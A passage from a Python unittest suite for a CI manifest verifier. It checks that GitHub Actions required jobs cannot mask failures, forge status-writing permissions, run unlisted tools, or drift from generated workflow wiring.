            _RG_CLASSIFY + self._RESTORE + run + noop
            + self._save(f"{_MAIN} && steps.cls.outputs.code != 'false' && {self._HIT}"),
        ):
            with self.subTest(steps=steps):
                self.assertPasses(_rg_wf(_rg_job("g", steps)))

    def test_main_only_guard_refused_off_a_cache_save(self) -> None:
        for steps in (
            _RG_DECIDE + f"- run: echo x\n  if: {_MAIN}\n",
            _RG_DECIDE + self._save(_MAIN, "actions/cache/restore"),
            _RG_DECIDE + self._save(_MAIN, "actions/checkout"),
        ):
            with self.subTest(steps=steps):
                self.assertRefused("STEP_GUARD_UNADMITTED", _rg_wf(_rg_job("g", steps)))

    def test_main_only_guard_on_the_decider_refused(self) -> None:
        self.assertRefused("NO_DECIDER", _rg_wf(_rg_job("g", f"- run: {_RG_VERDICT}\n  if: {_MAIN}\n")))

    def test_main_only_save_with_a_stray_or_misplaced_term_refused(self) -> None:
        for steps in (
            self._RESTORE + _RG_DECIDE + self._save(f"{_MAIN} && github.actor == 'x'"),
            self._RESTORE + _RG_DECIDE + self._save(f"{_MAIN} || {self._HIT}"),
            self._RESTORE + _RG_DECIDE + self._save(f"{_MAIN} && {self._HIT} && {self._HIT}"),
            self._RESTORE + _RG_DECIDE + self._save(f"{_MAIN} && {_MAIN}"),
            _RG_DECIDE + self._save(f"{_MAIN} && {self._HIT}") + self._RESTORE,
            "- id: c\n  run: echo cache-hit=true\n" + _RG_DECIDE + self._save(f"{_MAIN} && {self._HIT}"),
            self._RESTORE + _RG_DECIDE + self._save(f"{_MAIN} && steps.cls.outputs.code != 'false'"),
        ):
            with self.subTest(steps=steps):
                self.assertRefused("STEP_GUARD_UNADMITTED", _rg_wf(_rg_job("g", steps)))


class TestRequiredJobHoldsDecider(_GuardFixture):
    """T5: a job reporting a required context holds a decider; the inline
    and known-skip tables are closed and refuse a stale row."""

    def test_no_decider_refused(self) -> None:
        for steps in (
            "- uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n- run: true\n",
            "- run: python3 .github/ci/deterministic_checks_output.py\n",
            "- run: python3 .github/ci/release_only.py\n",
            f"- run: {_RG_VERDICT}\n  continue-on-error: true\n",
            f"- run: {_RG_VERDICT} --help\n",
        ):
            with self.subTest(steps=steps):
                self.assertRefused("NO_DECIDER", _rg_wf(_rg_job("g", steps)))

    def test_inline_decider_row(self) -> None:
        steps = "- name: Run it\n  run: ./x.sh\n"
        self.assertRefused("NO_DECIDER", _rg_wf(_rg_job("g", steps)))
        self.assertPasses(_rg_wf(_rg_job("g", steps)), inline={("g.yml", "g"): "Run it"})
        unnamed = "- run: |\n    ./x.sh\n"
        self.assertPasses(_rg_wf(_rg_job("g", unnamed)), inline={("g.yml", "g"): "./x.sh"})
        for bad in (
            steps + "  continue-on-error: true\n",
            steps + "  if: always()\n",
        ):
            with self.subTest(bad=bad):
                self.assertRefused("NO_DECIDER", _rg_wf(_rg_job("g", bad)), inline={("g.yml", "g"): "Run it"})
        self.assertRefused(
            "INLINE_DECIDER_UNADMITTED", _rg_wf(_rg_job("g", steps + "  continue-on-error: false\n")),
            inline={("g.yml", "g"): "Run it"},
        )

    def test_inline_decider_action_bound_to_script_actions_row(self) -> None:
        pin = "vendor/vm@3d3c42e5aac5ba805825da76410c181273ba90b1"
        row = {pin: verify_manifest.ScriptAction(frozenset({"run", "prepare"}), "fails on a failed script")}
        inline = {("g.yml", "g"): "Run it"}

        def step(uses: str, with_: str = "  with:\n    run: ./x.sh\n") -> str:
            return f"- name: Run it\n  uses: {uses}\n" + with_

        self.assertPasses(_rg_wf(_rg_job("g", step(pin))), inline=inline, actions=row)
        self.assertPasses(
            _rg_wf(_rg_job("g", step(pin, "  with:\n    prepare: x\n    run: ./x.sh\n"))), inline=inline, actions=row
        )
        for bad in (
            step(pin),
            step("vendor/vm@0000000000000000000000000000000000000000"),
            step("vendor/vm@v1"),
            step("other/vm@3d3c42e5aac5ba805825da76410c181273ba90b1"),
        ):
            with self.subTest(uses=bad, actions={}):
                self.assertRefused("INLINE_DECIDER_UNADMITTED", _rg_wf(_rg_job("g", bad)), inline=inline,
                                   actions=({} if bad == step(pin) else row))
                self.assertRefused("NO_DECIDER", _rg_wf(_rg_job("g", bad)), inline=inline,
                                   actions=({} if bad == step(pin) else row))
        for with_ in (
            "",
            "  with:\n    prepare: x\n",
            "  with:\n    run: ./x.sh\n    debug-on-error: true\n",
            "  with:\n    run: ./x.sh\n  continue-on-error: false\n",
        ):
            with self.subTest(with_=with_):
                self.assertRefused("INLINE_DECIDER_UNADMITTED", _rg_wf(_rg_job("g", step(pin, with_))),
                                   inline=inline, actions=row)

    def test_inline_decider_row_binds_exactly_one_step(self) -> None:
        one = "- name: Run it\n  run: ./x.sh\n"
        self.assertPasses(_rg_wf(_rg_job("g", one)), inline={("g.yml", "g"): "Run it"})
        two = one + "- name: Run it\n  run: ./y.sh\n  if: always()\n"
        self.assertRefused("DECIDER_ROW_AMBIGUOUS", _rg_wf(_rg_job("g", two)), inline={("g.yml", "g"): "Run it"})

    def test_script_actions_row_rules(self) -> None:
        pin = "vendor/vm@3d3c42e5aac5ba805825da76410c181273ba90b1"
        wf = _rg_wf(_rg_job("g", f"- name: Run it\n  uses: {pin}\n  with:\n    run: ./x.sh\n"))
        inline = {("g.yml", "g"): "Run it"}
        ok = verify_manifest.ScriptAction(frozenset({"run"}), "fails on a failed script")
        self.assertPasses(wf, inline=inline, actions={pin: ok})
        self.assertRefused("SCRIPT_ACTION_ROW_INVALID", wf, inline=inline,
                           actions={pin: verify_manifest.ScriptAction(frozenset({"run"}), " ")})
        self.assertRefused("SCRIPT_ACTION_ROW_INVALID", wf, inline=inline, actions={pin: ok, "vendor/vm@v1": ok})
        self.assertRefused(
            "SCRIPT_ACTION_ROW_INVALID", wf, inline=inline,
            actions={pin: ok, "vendor/other@3d3c42e5aac5ba805825da76410c181273ba90b1": ok},
        )

    def test_live_script_actions_admit_no_failure_swallowing_input(self) -> None:
        self.assertTrue(verify_manifest.SCRIPT_ACTIONS)
        for uses, row in verify_manifest.SCRIPT_ACTIONS.items():
            with self.subTest(uses=uses):
                self.assertRegex(uses, verify_manifest.PINNED_REMOTE_USES_RE)
                self.assertIn("run", row.inputs)
                self.assertNotIn("debug-on-error", row.inputs)
                self.assertTrue(row.why.strip())

    def test_stale_inline_decider_row_refused(self) -> None:
        wf = _rg_wf(_rg_job("g", _RG_DECIDE + "- name: Run it\n  run: ./x.sh\n") + _rg_job("o", "- run: true\n"))
        for row in ({("g.yml", "g"): "Run it"}, {("g.yml", "o"): "x"}, {("g.yml", "g"): "Missing"}):
            with self.subTest(row=row):
                self.assertRefused("DECIDER_ROW_STALE", wf, inline=row)
        wf = _rg_wf(_rg_job("g", "- name: Run it\n  run: ./x.sh\n"))
        self.assertRefused("DECIDER_ROW_STALE", wf, inline={("g.yml", "g"): "Missing"})

    def test_job_level_continue_on_error_refused_on_every_held_job(self) -> None:
        mask_values = ("true", "false", "${{ matrix.experimental }}", "${{ github.event_name == 'push' }}")
        prep = _rg_job("p", _RG_DECIDE)
        self.assertPasses(_rg_wf(_rg_job("g", _RG_DECIDE)))
        self.assertPasses(_rg_wf(prep + _rg_job("g", _RG_DECIDE, needs="[changes, p]")))
        for value in mask_values:
            coe = f"    continue-on-error: {value}\n"
            with self.subTest(job="reporting", value=value):
                self.assertRefused("JOB_MASKED", _rg_wf(_rg_job("g", _RG_DECIDE, extra=coe)))
            with self.subTest(job="needed", value=value):
                wf = _rg_wf(_rg_job("p", _RG_DECIDE, extra=coe) + _rg_job("g", _RG_DECIDE, needs="[changes, p]"))
                self.assertRefused("JOB_MASKED", wf)
            with self.subTest(job="inline", value=value):
                wf = _rg_wf(_rg_job("g", "- name: Run it\n  run: ./x.sh\n", extra=coe))
                self.assertRefused("JOB_MASKED", wf, inline={("g.yml", "g"): "Run it"})
            with self.subTest(job="known-skip", value=value):
                skipping = "- id: probe\n  run: echo available=false\n- run: ./x.sh\n  if: steps.probe.outputs.available == 'true'\n"
                self.assertRefused("JOB_MASKED", _rg_wf(_rg_job("g", skipping, extra=coe)),
                                   skips={("g.yml", "g"): "no runner"})
        info = [{"context": "g", "disposition": "gate", "producer": "g.yml"},
                {"context": "o", "disposition": "informational", "producer": "g.yml"}]
        self.assertPasses(
            _rg_wf(_rg_job("g", _RG_DECIDE) + _rg_job("o", "- run: ./x.sh\n", extra="    continue-on-error: true\n")),
            entries=info,
        )

    def test_known_skip_row(self) -> None:
        skipping = "- id: probe\n  run: echo available=false\n- run: ./x.sh\n  if: steps.probe.outputs.available == 'true'\n"
        wf = _rg_wf(_rg_job("g", skipping))
        self.assertRefused("STEP_GUARD_UNADMITTED", wf)
        self.assertPasses(wf, skips={("g.yml", "g"): "no runner"})
        self.assertRefused("KNOWN_SKIP_ROW_STALE", _rg_wf(_rg_job("g", _RG_DECIDE)), skips={("g.yml", "g"): "x"})
        self.assertRefused("KNOWN_SKIP_ROW_STALE", wf, skips={("g.yml", "o"): "x"})
        # The row never exempts the job guard.
        self.assertRefused("JOB_GUARD_UNADMITTED", _rg_wf(_rg_job("g", skipping, "github.actor == 'x'")),
                           skips={("g.yml", "g"): "no runner"})

    def test_inline_decider_empty_script_refused(self) -> None:
        pin = "vendor/vm@3d3c42e5aac5ba805825da76410c181273ba90b1"
        row = {pin: verify_manifest.ScriptAction(frozenset({"run"}), "fails on a failed script")}
        inline = {("g.yml", "g"): "Run it"}
        self.assertPasses(_rg_wf(_rg_job("g", "- name: Run it\n  run: ./x.sh\n")), inline=inline)
        for steps in (
            "- name: Run it\n  run: ''\n",
            "- name: Run it\n  run: '  # nothing'\n",
            f"- name: Run it\n  uses: {pin}\n  with:\n    run: ''\n",
            f"- name: Run it\n  uses: {pin}\n  with:\n    run: '# nothing'\n",
        ):
            with self.subTest(steps=steps):
                self.assertRefused("INLINE_DECIDER_UNADMITTED", _rg_wf(_rg_job("g", steps)), inline=inline,
                                   actions=row)
                self.assertRefused("NO_DECIDER", _rg_wf(_rg_job("g", steps)), inline=inline, actions=row)

    def test_live_required_jobs_hold_closed_guards_and_deciders(self) -> None:
        errors: list[str] = []
        wfs = _load(verify_manifest.REPO_ROOT, errors)
        raw = verify_manifest.load_manifest()["checks"]
        typed = verify_manifest.check_manifest_references(wfs, raw, [])
        verify_manifest.check_required_guards(wfs, typed, raw, errors)
        self.assertEqual(errors, [])


_RG_MIRROR_A = "bash tools/a.sh"
_RG_MIRROR_B = "bash tools/b.sh"


class TestMirroredStepSound(_GuardFixture):
    """A step running a command a `local:` block mirrors fails when that
    command fails, and runs it as its local twin does: every command bash
    reads in it is a mirrored line (no `set +e`, `trap`, `exit`, separator,
    or comment continuation hiding another), several commands run under a
    shell that stops at the first failure, and its env is closed."""

    ENTRIES = [{
        "context": "g", "disposition": "gate", "producer": "g.yml",
        "local": {"tier": "quick", "run": [_RG_MIRROR_A, _RG_MIRROR_B]},
    }]
    ENV: dict = {}

    def step(self, script: str, extra: str = "") -> str:
        body = "".join(f"    {ln}\n" for ln in script.splitlines())
        return "- name: Lint\n  run: |\n" + body + extra

    def wf(self, script: str, extra: str = "", job_extra: str = "") -> str:
        return _rg_wf(_rg_job("g", self.step(script, extra), extra=job_extra))

    def test_sound_mirrored_steps_decide(self) -> None:
        for script, extra in (
            (_RG_MIRROR_A, ""),
            (f"{_RG_MIRROR_A}\n{_RG_MIRROR_B}", ""),
            (f"# self-test first\n{_RG_MIRROR_A}\n\n{_RG_MIRROR_B}", ""),
            (f"{_RG_MIRROR_A}\n{_RG_MIRROR_B}", "  shell: bash\n"),
            (_RG_MIRROR_A, "  shell: pwsh\n"),
            (_RG_MIRROR_A, "  env:\n    IPE_E2E: '1'\n"),
        ):
            with self.subTest(script=script, extra=extra):
                rows = {"IPE_E2E": frozenset({"1"})} if "env:" in extra else self.ENV
                self.assertPasses(self.wf(script, extra), entries=self.ENTRIES, env_rows=rows)

    def test_unmirrored_line_refused(self) -> None:
        for script in (
            f"set +e\n{_RG_MIRROR_A}\n{_RG_MIRROR_B}\ntrue",
            f"trap 'exit 0' EXIT\n{_RG_MIRROR_A}\n{_RG_MIRROR_B}",
            f"exit 0\n{_RG_MIRROR_A}",
            f"{_RG_MIRROR_A}\necho done",
        ):
            with self.subTest(script=script):
                self.assertRefused("MIRRORED_STEP_UNADMITTED", self.wf(script), entries=self.ENTRIES,
                                   env_rows=self.ENV)
                self.assertRefused("NO_DECIDER", self.wf(script), entries=self.ENTRIES, env_rows=self.ENV)

    def test_line_hidden_from_the_mirror_refused(self) -> None:
        for script in (
            # The mirror joins a comment's trailing backslash; bash does not.
            f"{_RG_MIRROR_A} # self-test \\\ntrap 'exit 0' EXIT\n{_RG_MIRROR_B}",
            # A quote across lines: the mirror skips both lines, bash runs `exit 0`.
            f"{_RG_MIRROR_A}\necho \"\n\"; exit 0",
            f"{_RG_MIRROR_A}; true",
            f"{_RG_MIRROR_A} > /dev/null",
            f"({_RG_MIRROR_A})",
        ):
            with self.subTest(script=script):
                self.assertRefused("MIRRORED_STEP_UNADMITTED", self.wf(script), entries=self.ENTRIES,
                                   env_rows=self.ENV)

    def test_several_commands_under_a_non_stopping_shell_refused(self) -> None:
        both = f"{_RG_MIRROR_A}\n{_RG_MIRROR_B}"
        for extra, job_extra in (
            ("  shell: pwsh\n", ""),
            ("  shell: powershell\n", ""),
            ("", "    defaults:\n      run:\n        shell: pwsh\n"),
        ):
            with self.subTest(extra=extra, job_extra=job_extra):
                self.assertRefused("MIRRORED_STEP_UNADMITTED", self.wf(both, extra, job_extra),
                                   entries=self.ENTRIES, env_rows=self.ENV)
        windows = self.wf(both).replace("runs-on: ubuntu-latest", "runs-on: windows-latest")
        self.assertRefused("MIRRORED_STEP_UNADMITTED", windows, entries=self.ENTRIES, env_rows=self.ENV)
        self.assertPasses(self.wf(both, "  shell: bash\n").replace("ubuntu-latest", "windows-latest"),
                          entries=self.ENTRIES, env_rows=self.ENV)

    def test_unadmitted_env_refused(self) -> None:
        for extra, job_extra in (
            ("  env:\n    CARGO_ALIAS_CLIPPY: check\n", ""),
            ("  env:\n    RUSTFLAGS: --cap-lints=allow\n", ""),
            ("  env:\n    IPE_E2E: '0'\n", ""),
            ("", "    env:\n      CARGO_ALIAS_CLIPPY: check\n"),
        ):
            with self.subTest(extra=extra, job_extra=job_extra):
                self.assertRefused("MIRRORED_STEP_UNADMITTED", self.wf(_RG_MIRROR_A, extra, job_extra),
                                   entries=self.ENTRIES, env_rows=self.ENV)
        wf_env = self.wf(_RG_MIRROR_A).replace("permissions:", "env:\n  CARGO_ALIAS_CLIPPY: check\npermissions:")
        self.assertRefused("MIRRORED_STEP_UNADMITTED", wf_env, entries=self.ENTRIES, env_rows=self.ENV)

    def test_masked_mirrored_step_refused_beside_another_decider(self) -> None:
        steps = f"- run: {_RG_MIRROR_A}\n- run: {_RG_MIRROR_B} || true\n"
        self.assertRefused("MIRRORED_STEP_UNADMITTED", _rg_wf(_rg_job("g", steps)), entries=self.ENTRIES,
                           env_rows=self.ENV)
        coe = f"- run: {_RG_MIRROR_A}\n- run: {_RG_MIRROR_B}\n  continue-on-error: true\n"
        self.assertRefused("MIRRORED_STEP_UNADMITTED", _rg_wf(_rg_job("g", coe)), entries=self.ENTRIES,
                           env_rows=self.ENV)

    def test_stale_env_row_refused(self) -> None:
        wf = self.wf(_RG_MIRROR_A, "  env:\n    IPE_E2E: '1'\n")
        self.assertPasses(wf, entries=self.ENTRIES, env_rows={"IPE_E2E": frozenset({"1"})})
        for rows in (
            {"IPE_E2E": frozenset({"1", "0"})},
            {"IPE_E2E": frozenset({"1"}), "CARGO_TERM_COLOR": frozenset({"always"})},
        ):
            with self.subTest(rows=rows):
                self.assertRefused("MIRRORED_ENV_ROW_STALE", wf, entries=self.ENTRIES, env_rows=rows)


class TestToolInvocationsClosed(unittest.TestCase):
    """T4: every `.github/ci` tool a workflow runs is a listed (tool, argv)
    pair; a maintainer-only invocation never runs in CI; a row no step runs
    is stale."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = self._tmp.name

    def errors(self, run: str, table: dict | None = None, stale: bool = False) -> list[str]:
        _write(os.path.join(self.root, "workflows", "g.yml"), _rg_wf(_rg_job("g", f"- run: {run}\n", None, None), False))
        errors: list[str] = []
        verify_manifest.check_tool_invocations(_load(self.root, errors), errors, table, stale)
        return errors

    def assertKind(self, kind: str, run: str, **kw: object) -> None:
        errors = self.errors(run, **kw)  # type: ignore[arg-type]
        self.assertTrue(any(e.endswith(f"[{kind}]") for e in errors), (kind, errors))

    def test_refusals(self) -> None:
        for run, kind in (
            ("python3 .github/ci/verify-manifest.py --help", "TOOL_ARGV_UNLISTED"),
            ("python3 .github/ci/generate_wiring.py --write", "MAINTAINER_TOOL_IN_WORKFLOW"),
            ("python3 .github/ci/check_required_set.py --write", "TOOL_ARGV_UNLISTED"),
            ("python3 .github/ci/check_required_set.py --render-put rs.json", "MAINTAINER_TOOL_IN_WORKFLOW"),
            ("python3 .github/ci/action_metadata.py --write", "MAINTAINER_TOOL_IN_WORKFLOW"),
            ("python3 .github/ci/strict_yaml.py", "TOOL_UNLISTED"),
            ("python3 .github/ci/new.py", "TOOL_UNLISTED"),
            ("python3 .github/ci/e2e_shard.py --plan --extra", "TOOL_ARGV_UNLISTED"),
        ):
            with self.subTest(run=run):
                self.assertKind(kind, run)

    def test_listed_invocation_passes_and_stale_row_refused(self) -> None:
        self.assertEqual(self.errors("python3 .github/ci/e2e_shard.py --plan"), [])
        V = verify_manifest.ToolRole.VERDICT
        table = {"e2e_shard.py": {("--plan",): V, ("--lint",): V}}
        self.assertKind("TOOL_ROW_STALE", "python3 .github/ci/e2e_shard.py --plan", table=table, stale=True)
        self.assertEqual(self.errors("python3 .github/ci/e2e_shard.py --plan",
                                     table={"e2e_shard.py": {("--plan",): V}}, stale=True), [])

    def test_live_tool_invocations_listed_and_no_row_stale(self) -> None:
        errors: list[str] = []
        verify_manifest.check_tool_invocations(_load(verify_manifest.REPO_ROOT, errors), errors)
        self.assertEqual(errors, [])


class TestNoForgingToken(unittest.TestCase):
    """T8: no token can write a commit status or a check run (a forged
    required context); every other write grant is a reviewed row."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = self._tmp.name

    def errors(self, text: str, fname: str = "w.yml", grants: dict | None = None) -> list[str]:
        _write(os.path.join(self.root, "workflows", fname), text)
        errors: list[str] = []
        verify_manifest.check_permissions(_load(self.root, errors), errors, {} if grants is None else grants)
        return errors

    def assertKind(self, kind: str, text: str, **kw: object) -> None:
        errors = self.errors(text, **kw)  # type: ignore[arg-type]
        self.assertTrue(any(e.endswith(f"[{kind}]") for e in errors), (kind, errors))

    def test_forging_grants_refused_at_every_level(self) -> None:
        for scope in ("statuses", "checks"):
            top = _TL_OK.replace("  contents: read\n", f"  contents: read\n  {scope}: write\n")
            job = _TL_OK.replace("  a:\n", f"  a:\n    permissions:\n      {scope}: write\n")
            for text, fname in ((top, "w.yml"), (job, "w.yml"), (top, "release.yml")):
                with self.subTest(scope=scope, fname=fname, text=text):
                    grants = {(fname, None, scope): "x", (fname, "a", scope): "x"}
                    self.assertKind("PERMISSIONS_FORGING", text, fname=fname, grants=grants)
        for text in (
            _TL_OK.replace("permissions:\n  contents: read\n", "permissions: write-all\n"),
            _TL_OK.replace("  a:\n", "  a:\n    permissions: write-all\n"),
        ):
            with self.subTest(text=text):
                errors = self.errors(text)
                self.assertTrue(any("is `write-all`" in e and e.endswith("[PERMISSIONS_FORGING]") for e in errors), errors)

    def test_unlisted_write_grant_refused_and_listed_admitted(self) -> None:
        text = _TL_OK.replace("  contents: read\n", "  contents: write\n")
        self.assertKind("WRITE_GRANT_UNLISTED", text)
        self.assertEqual(self.errors(text, grants={("w.yml", None, "contents"): "why"}), [])
        # A row binds its level: a workflow-level row does not admit a job grant.
        job = _TL_OK.replace("  a:\n", "  a:\n    permissions:\n      contents: write\n")
        self.assertKind("WRITE_GRANT_UNLISTED", job, grants={("w.yml", None, "contents"): "why"})

    def test_stale_write_grant_row_refused(self) -> None:
        for row in (("w.yml", None, "contents"), ("w.yml", "a", "actions"), ("gone.yml", None, "pages")):
            with self.subTest(row=row):
                self.assertKind("WRITE_GRANT_ROW_STALE", _TL_OK, grants={row: "why"})

    def test_live_grants_are_the_table(self) -> None:
        errors: list[str] = []
        verify_manifest.check_permissions(_load(verify_manifest.REPO_ROOT, errors), errors)
        self.assertEqual(errors, [])


class TestBrowserE2eRunScriptParity(unittest.TestCase):
    """`tools/scripts/browser-e2e/run.sh` serves every app the `browser-e2e`
    job serves, on the port the job gives it, and builds every browser bundle
    the job builds, so a local run drives every spec the job runs."""

    REPO = os.path.dirname(os.path.dirname(HERE))

    def _job(self) -> dict:
        import yaml

        with open(os.path.join(self.REPO, ".github", "workflows", "ci.yml")) as f:
            workflow = yaml.safe_load(f)
        return workflow["jobs"]["browser-e2e"]

    def _run_sh(self) -> str:
        with open(os.path.join(self.REPO, "tools", "scripts", "browser-e2e", "run.sh")) as f:
            return f.read()

    def test_run_sh_serves_every_job_app_on_its_port(self) -> None:
        import re

        job = self._job()
        run_sh = self._run_sh()
        ports = {k: str(v) for k, v in job["env"].items() if re.fullmatch(r"IPE_[A-Z_]+_PORT", k)}
        self.assertGreaterEqual(len(ports), 4, ports)
        for key, port in ports.items():
            exported = re.search(r'^export %s="\$(\w+)"$' % key, run_sh, re.M)
            self.assertIsNotNone(exported, "run.sh exports no %s" % key)
            assert exported is not None
            default = re.search(
                r'^%s="\$\{\d+:-(\d+)\}"$' % exported.group(1), run_sh, re.M
            )
            self.assertIsNotNone(default, "run.sh gives %s no default port" % key)
            assert default is not None
            self.assertEqual(default.group(1), port, key)
            served = re.search(r'^serve ([\w-]+) "\$%s"$' % exported.group(1), run_sh, re.M)
            self.assertIsNotNone(served, "run.sh serves nothing on %s" % key)
        built = set()
        for step in job["steps"]:
            built.update(re.findall(r"examples/shapes/web/([\w-]+)(?=[\s\"'])", str(step.get("run", ""))))
        served_apps = set(re.findall(r'^(?:serve|bundle_client) ([\w-]+)\b', run_sh, re.M))
        self.assertTrue(built, "the job builds no example app")
        self.assertEqual(served_apps, built)


class TestGeneratedWiring(unittest.TestCase):
    """Check 34: the generated CI wiring equals its generated text, and each
    generated job loads as exactly its generated mapping, so a key written
    below an end marker (which YAML joins to the job above it) is refused."""

    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = tmp.name
        shutil.copytree(os.path.join(verify_manifest.REPO_ROOT, "workflows"), os.path.join(self.root, "workflows"))
        os.makedirs(os.path.join(self.root, "ci"))
        for name in ("check-manifest.yml", "deterministic-checks.json", "test-claims.yml", "required-set.json"):
            shutil.copyfile(os.path.join(verify_manifest.REPO_ROOT, "ci", name), os.path.join(self.root, "ci", name))

    def errors(self) -> list[str]:
        errors: list[str] = []
        verify_manifest.check_generated_wiring(_load(self.root, []), errors)
        return errors

    def edit(self, old: str, new: str) -> None:
        path = os.path.join(self.root, "workflows", "ci.yml")
        with open(path, encoding="utf-8") as f:
            text = f.read()
        self.assertEqual(text.count(old), 1, old)
        with open(path, "w", encoding="utf-8") as f:
            f.write(text.replace(old, new))

    def test_live_tree_is_clean(self) -> None:
        errors: list[str] = []
        verify_manifest.check_generated_wiring(_load(verify_manifest.REPO_ROOT, []), errors)
        self.assertEqual(errors, [])

    def test_scratch_copy_is_clean(self) -> None:
        self.assertEqual(self.errors(), [])

    def test_region_drift_refused(self) -> None:
        self.edit("    needs: [changes, test-prep, e2e, seal-slice-cover]\n", "    needs: [changes, test-prep, e2e]\n")
        self.assertEqual(self.errors(), [
            "check 34: .github/workflows/ci.yml: region 'verdict seal-slice' differs from its generated text; "
            "regenerate it: python3 .github/ci/generate_wiring.py --write",
        ])

    def test_key_below_an_end_marker_refused(self) -> None:
        for end, job in (("  # <<< generated: verdict seal-slice\n", "seal-slice"),
                         ("  # <<< generated: test-watchers\n", None)):
            with self.subTest(end=end):
                self.setUp()
                self.edit(end, end + "    continue-on-error: true\n")
                errors = self.errors()
                self.assertEqual(len(errors), 1, errors)
                self.assertIn("does not load as its generated text (a key outside the markers joins it)", errors[0])
                if job is not None:
                    self.assertIn(f"job {job!r}", errors[0])

    def test_generator_refusal_is_reported(self) -> None:
        self.edit("  # <<< generated: test-watchers\n", "")
        errors = self.errors()
        self.assertEqual(len(errors), 1, errors)
        self.assertTrue(errors[0].startswith("check 34: generate_wiring: ") and errors[0].endswith("; refused"), errors)


class TestMergeGroupTestWatchers(unittest.TestCase):
    """The merge-group fail-fast watchers are exactly the jobs generated from
    `deterministic-checks.json`'s `test_watchers`, each equal to
    `generate_wiring.watcher_job` as loaded;
    every reshaping that could cancel a run on anything but a proven test red
    of its own producer, or outside the merge queue, is refused."""

    CI = os.path.join(verify_manifest.REPO_ROOT, "workflows", "ci.yml")
    SSOT = os.path.join(verify_manifest.REPO_ROOT, "ci", "deterministic-checks.json")
    WATCHER = verify_manifest.TEST_WATCHER_PREFIX + "e2e"

    def setUp(self) -> None:
        with open(self.CI) as f:
            self.ci = f.read()
        with open(self.SSOT) as f:
            self.ssot = json.load(f)

    # A scratch tree holds ci.yml alone, so check 0 finds the other workflows'
    # grant rows stale and check 11 (handed no gate contexts) finds no tests
    # job aggregated by a required verdict: the unmutated copy's only errors,
    # dropped from every mutant's.
    NOISE = ("[WRITE_GRANT_ROW_STALE]", "is aggregated by no required phase verdict")

    def run_checks(self, ci: str, ssot: object, *, also: bool = False) -> list[str]:
        """`check_test_watchers` over a scratch tree holding `ci` and `ssot`;
        with `also`, checks 0 (permissions), 8 and 11 too, less `NOISE` that
        names no ci.yml grant."""
        return [
            e for e in self._run(ci, ssot, also)
            if not any(n in e for n in self.NOISE) or e.startswith("ci.yml: job")
        ]

    def _run(self, ci: str, ssot: object, also: bool) -> list[str]:
        with tempfile.TemporaryDirectory() as tmp:
            _write(os.path.join(tmp, "workflows", "ci.yml"), ci)
            _write(
                os.path.join(tmp, "ci", "deterministic-checks.json"),
                ssot if isinstance(ssot, str) else json.dumps(ssot),
            )
            errors: list[str] = []
            wfs = _load(tmp, errors)
            self.assertEqual(errors, [], "the scratch ci.yml must load clean")
            verify_manifest.check_test_watchers(wfs, errors)
            if also:
                verify_manifest.check_permissions(wfs, errors)
                verify_manifest.check_merge_queue(wfs, set(), errors)
                verify_manifest.check_phase_routing(wfs, set(), errors)
            return errors

    def block(self, watcher: str | None = None) -> str:
        """One watcher job's text, up to the blank line that ends it."""
        head = f"\n  {watcher or self.WATCHER}:\n"
        start = self.ci.index(head) + 1
        return self.ci[start : self.ci.index("\n\n", start) + 1]

    def mutate(self, old: str, new: str) -> str:
        block = self.block()
        self.assertEqual(block.count(old), 1, old)
        return self.ci.replace(block, block.replace(old, new))

    def assertRefused(self, errors: list[str], *needles: str) -> None:
        for needle in needles:
            self.assertTrue(any(needle in e for e in errors), f"{needle!r} not in {errors}")

    def test_live_tree_is_clean(self) -> None:
        errors: list[str] = []
        verify_manifest.check_test_watchers(_load(verify_manifest.REPO_ROOT, errors), errors)
        self.assertEqual(errors, [])

    def test_live_watcher_set_is_the_ssot(self) -> None:
        wfs = verify_manifest.WorkflowSet.load(verify_manifest.REPO_ROOT)
        ids = {j.job_id for j in wfs.get("ci.yml").jobs if j.job_id.startswith(verify_manifest.TEST_WATCHER_PREFIX)}
        self.assertEqual(ids, {verify_manifest.TEST_WATCHER_PREFIX + p for p in self.ssot["test_watchers"]})

    def test_scratch_copy_is_clean(self) -> None:
        raw = self._run(self.ci, self.ssot, True)
        self.assertTrue(raw, "the scratch tree's known noise is present")
        self.assertEqual(self.run_checks(self.ci, self.ssot, also=True), [])

    def test_missing_watcher_refused(self) -> None:
        errors = self.run_checks(self.ci.replace(self.block(), ""), self.ssot)
        self.assertRefused(errors, f"test watcher {self.WATCHER!r} is missing")

    def test_watcher_not_in_generated_set_refused(self) -> None:
        ssot = dict(self.ssot, test_watchers=[p for p in self.ssot["test_watchers"] if p != "e2e"])
        errors = self.run_checks(self.ci, ssot, also=True)
        self.assertRefused(errors, f"job {self.WATCHER!r} is not a generated test watcher", "[WRITE_GRANT_UNLISTED]")

    def test_watcher_outside_ci_yml_refused(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            _write(os.path.join(tmp, "workflows", "ci.yml"), self.ci)
            _write(
                os.path.join(tmp, "workflows", "other.yml"),
                "name: o\non: push\npermissions: {}\njobs:\n"
                f"  {self.WATCHER}:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo\n",
            )
            _write(os.path.join(tmp, "ci", "deterministic-checks.json"), json.dumps(self.ssot))
            errors: list[str] = []
            verify_manifest.check_test_watchers(_load(tmp, errors), errors)
        self.assertRefused(errors, "test watchers live only in ci.yml")

    def test_extra_permission_refused(self) -> None:
        ci = self.mutate("      contents: read\n", "      contents: read\n      pull-requests: write\n")
        errors = self.run_checks(ci, self.ssot, also=True)
        self.assertRefused(errors, "is not its generated job (it differs at `permissions:`", "[WRITE_GRANT_UNLISTED]")

    def test_extra_job_key_refused(self) -> None:
        ci = self.mutate("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    continue-on-error: true\n")
        self.assertRefused(self.run_checks(ci, self.ssot), "is not its generated job (it differs at extra `continue-on-error:`")

    def test_not_merge_group_only_refused(self) -> None:
        for cond in ("failure()", "failure() && needs.changes.outputs.tests == 'true'", "always() && needs.changes.outputs.merge_group == 'true'"):
            with self.subTest(cond=cond):
                ci = self.mutate(f"    if: {verify_manifest.TEST_WATCHER_IF}\n", f"    if: {cond}\n")
